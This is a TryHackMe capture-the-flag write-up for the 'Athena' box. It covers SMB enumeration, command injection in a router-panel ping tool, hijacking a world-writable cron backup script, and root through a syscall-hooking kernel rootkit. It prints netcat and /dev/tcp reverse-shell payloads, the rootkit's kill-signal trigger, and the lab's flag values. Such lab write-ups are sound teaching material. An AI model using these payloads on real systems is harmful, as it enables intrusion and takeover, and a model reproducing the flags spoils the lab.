# TryHackMe — Athena

> **SMB NULL Session Enumeration | OS Command Injection (Ping Tool) | Writable Cron/Backup Script | Malicious Kernel Module (LKM) Privilege Escalation**

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange)
![Focus](https://img.shields.io/badge/Focus-Privilege%20Escalation-blue?style=flat-square)
![Status](https://img.shields.io/badge/Status-Completed-success?style=flat-square)

> A Greek-mythology-themed box with a very modern vulnerability chain. An anonymously-readable SMB share leaks a hidden admin panel, whose "Ping Tool" is vulnerable to command injection. A writable backup script picked up by a scheduled job pivots to a second user — who holds a `sudo` rule to load a single, specific kernel module: a custom rootkit that hands out root to any process that sends it the right signal.

---


## 🗺️ Attack Path Summary

```
Nmap scan (22, 80, 139, 445)
        │
        ▼
smbmap/smbclient → anonymous "public" share → hidden path "/myrouterpanel"
        │
        ▼
/myrouterpanel → "Ping Tool" → command injection (backtick payload)
        │
        ▼
Reverse shell as www-data
        │
        ▼
pspy64 → UID 1001 (athena) periodically runs /usr/share/backup/backup.sh
        │
        ▼
backup.sh is world-writable → plant reverse shell payload
        │
        ▼
Scheduled job re-runs the script → shell as athena → USER FLAG
        │
        ▼
sudo -l → insmod allowed on one specific module: venom.ko
        │
        ▼
Download and reverse-engineer venom.ko → syscall-hooking rootkit (kill signal backdoor)
        │
        ▼
sudo insmod venom.ko → kill -63 0; kill -57 0 → give_root() triggered
        │
        ▼
whoami → root → ROOT FLAG
```

---

## 1. Reconnaissance — Nmap Scan

```bash
nmap -sV -sC -p- 10.48.145.206
```

<img width="821" height="496" alt="1" src="https://github.com/user-attachments/assets/a389c4e5-b28d-4797-815d-59a8fd985c0e" />

**Results:**

|     Port     | Service |                              Version                               |
|--------------|---------|--------------------------------------------------------------------|
|    22/tcp    |   ssh   |                   OpenSSH 8.2p1 Ubuntu 4ubuntu0.5                  |
|    80/tcp    |   http  | Apache httpd 2.4.41 (Ubuntu) — title: *"Athena - Gods of Olympus"* |
| 139, 445/tcp |   smb   |            Samba smbd 4 — NetBIOS name: **ROUTERPANEL**            |

The NetBIOS name `ROUTERPANEL` is an early hint toward a hidden admin interface.

---

## 2. SMB Enumeration

```bash
smbmap -H 10.48.145.206
```

<img width="288" height="51" alt="2-1" src="https://github.com/user-attachments/assets/aa8ff028-70ad-4f20-a8ec-826112d956d4" />

<img width="930" height="143" alt="2-2" src="https://github.com/user-attachments/assets/3f3ebc95-9c82-498a-a7cb-0b0c25d6db2d" />

### Connecting anonymously

```bash
smbclient //10.48.145.206/public
```

<img width="515" height="106" alt="3" src="https://github.com/user-attachments/assets/3bf3b04d-9872-457e-b92a-7e93a5fd9718" />

<img width="946" height="453" alt="4" src="https://github.com/user-attachments/assets/77219f8e-62ca-4ef3-aa89-ba6f3c132902" />

A direct disclosure of a hidden admin path: **`/myrouterpanel`**.

---

## 3. Discovering the Ping Tool

### The main site

<img width="867" height="589" alt="5" src="https://github.com/user-attachments/assets/46e981d5-3a8e-4539-b527-d0103024be7a" />

Just a themed static page — nothing of interest beyond the SMB-leaked hint.

### `/myrouterpanel/`

<img width="732" height="478" alt="5-2" src="https://github.com/user-attachments/assets/b8ca4e8e-d776-4108-8b54-61e1bec06cd4" />

A "Simple Router Panel" (explicitly marked still in development) featuring a **Ping Tool** that takes a raw IP address — a classic OS command injection candidate.

---

## 4. Confirming and Exploiting Command Injection

### Baseline test

```
IP address: 10.10.10.10
```

<img width="326" height="160" alt="6-1" src="https://github.com/user-attachments/assets/6600f175-0b88-40cf-bfc5-8fb1c644ab4b" />

<img width="547" height="134" alt="6-2" src="https://github.com/user-attachments/assets/d99ba379-e965-4f71-9599-0b42fcddc91d" />

Standard behavior — confirming the backend shells out to the system `ping` command.

### Injecting a payload

Using backtick command substitution (rather than `;` or `|`, which may be filtered):

```
`nc -c sh 192.168.137.77 4444`
```

<img width="324" height="188" alt="7-1" src="https://github.com/user-attachments/assets/34d86899-7cac-4873-8052-f6a219c1daa9" />

### Catching the shell

```bash
nc -lnvp 4444
```

<img width="583" height="171" alt="7-2" src="https://github.com/user-attachments/assets/f7550734-00ce-4059-a8e7-1a62c860853f" />

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## 5. Enumeration as `www-data`

<img width="454" height="149" alt="8" src="https://github.com/user-attachments/assets/5154ab82-22dc-4ed3-b54a-1dccb21cf6ec" />

### Monitoring background processes

<img width="742" height="539" alt="9-1" src="https://github.com/user-attachments/assets/61228d9c-35d5-4d8d-9d3c-15b210f5f213" />

<img width="728" height="55" alt="9-2" src="https://github.com/user-attachments/assets/270e4c62-89c1-45b7-ac23-89b8afe09b29" />

```
CMD: UID=1001  /bin/bash /usr/share/backup/backup.sh
```

A scheduled job, run as a different user (UID `1001`, i.e. `athena`), executing a backup script.

---

## 6. Weaponizing the Backup Script

<img width="513" height="341" alt="10" src="https://github.com/user-attachments/assets/bd586f21-e6c2-44cb-b894-9c3aecb6824a" />

The script itself is **world-writable** — and since it runs as `athena` on a schedule, editing it directly is a straightforward path to code execution as that user.

### Planting a reverse shell

```bash
vim backup.sh
```

Prepended a reverse shell line to the top of the script:

```bash
sh -i >& /dev/tcp/192.168.137.77/5555 0>&1
```

<img width="463" height="34" alt="11-1" src="https://github.com/user-attachments/assets/08ae6460-392b-4903-a887-9ed5026669f9" />
<img width="572" height="283" alt="11-2" src="https://github.com/user-attachments/assets/128b85ab-4825-4f3b-a2ce-55f68f7ad01c" />

### Catching the shell as `athena`

```bash
nc -lnvp 5555
```

<img width="535" height="103" alt="11-3" src="https://github.com/user-attachments/assets/17dd9c72-eebe-48ad-813f-2280345b86a5" />

---

## 7. Capturing the User Flag

<img width="288" height="62" alt="12" src="https://github.com/user-attachments/assets/cbb4c034-d3ba-481a-8432-7824f30e55d5" />

🚩 **User flag:** `857c4a4fbac638afb6c7ee45eb3e1a28`

---

## 8. Finding the Privilege Escalation Vector

```bash
sudo -l
```

<img width="781" height="136" alt="13" src="https://github.com/user-attachments/assets/4c7a585c-2b54-488d-ab17-4ca387063e94" />

`athena` can load exactly **one specific kernel module** as root — the directory name is literally `...` (three dots used as an actual folder name, not a path-traversal artifact).

### Inspecting the module

<img width="938" height="118" alt="13-2" src="https://github.com/user-attachments/assets/46fb8fc1-2424-4c29-8ef1-519076a2d1fe" />

---

## 9. Reverse Engineering the Kernel Module

Transferred the module to the attacking machine for static analysis:

```bash
wget 10.48.145.206:8000/venom.ko
```

<img width="907" height="210" alt="14" src="https://github.com/user-attachments/assets/a9f9d659-fd62-48b9-a086-946bba9022fc" />

Disassembling/decompiling the module reveals a **syscall-hooking rootkit backdoor**:

<img width="354" height="114" alt="14-2" src="https://github.com/user-attachments/assets/74e6543e-50d6-4a1b-9d1f-b0940a1794f0" />

This module hooks the `kill` syscall and inspects the **signal number** argument. Sending specific "magic" signal values to any process triggers hidden backdoor behavior — including an in-kernel `give_root()` function that elevates the *calling process* to root. This is the same general technique used by well-known Linux rootkits (e.g. Diamorphine), repurposed here with custom magic signal values (`57` and `63`).

---

## 10. Exploiting the Rootkit

```bash
sudo /usr/sbin/insmod "/mnt/.../secret/venom.ko"
```

(Plain `insmod` without `sudo` fails with `Operation not permitted` — the module must be loaded via the permitted `sudo` rule.)

```bash
kill -63 0
kill -57 0
whoami
```

<img width="770" height="329" alt="15" src="https://github.com/user-attachments/assets/5be18ae4-6b6c-4982-a69d-26b7d35c0d43" />

Sending signal `63` followed by signal `57` to PID/PGID `0` triggers the module's hidden logic, and the current shell is elevated to **root**.

---

## 11. Capturing the Root Flag

<img width="325" height="38" alt="16" src="https://github.com/user-attachments/assets/b902d8a8-ed7a-49a2-9e78-372e3b57dc1c" />

🚩 **Root flag:** `aecd4a3497cd2ec4bc71a2315030bd48`

---
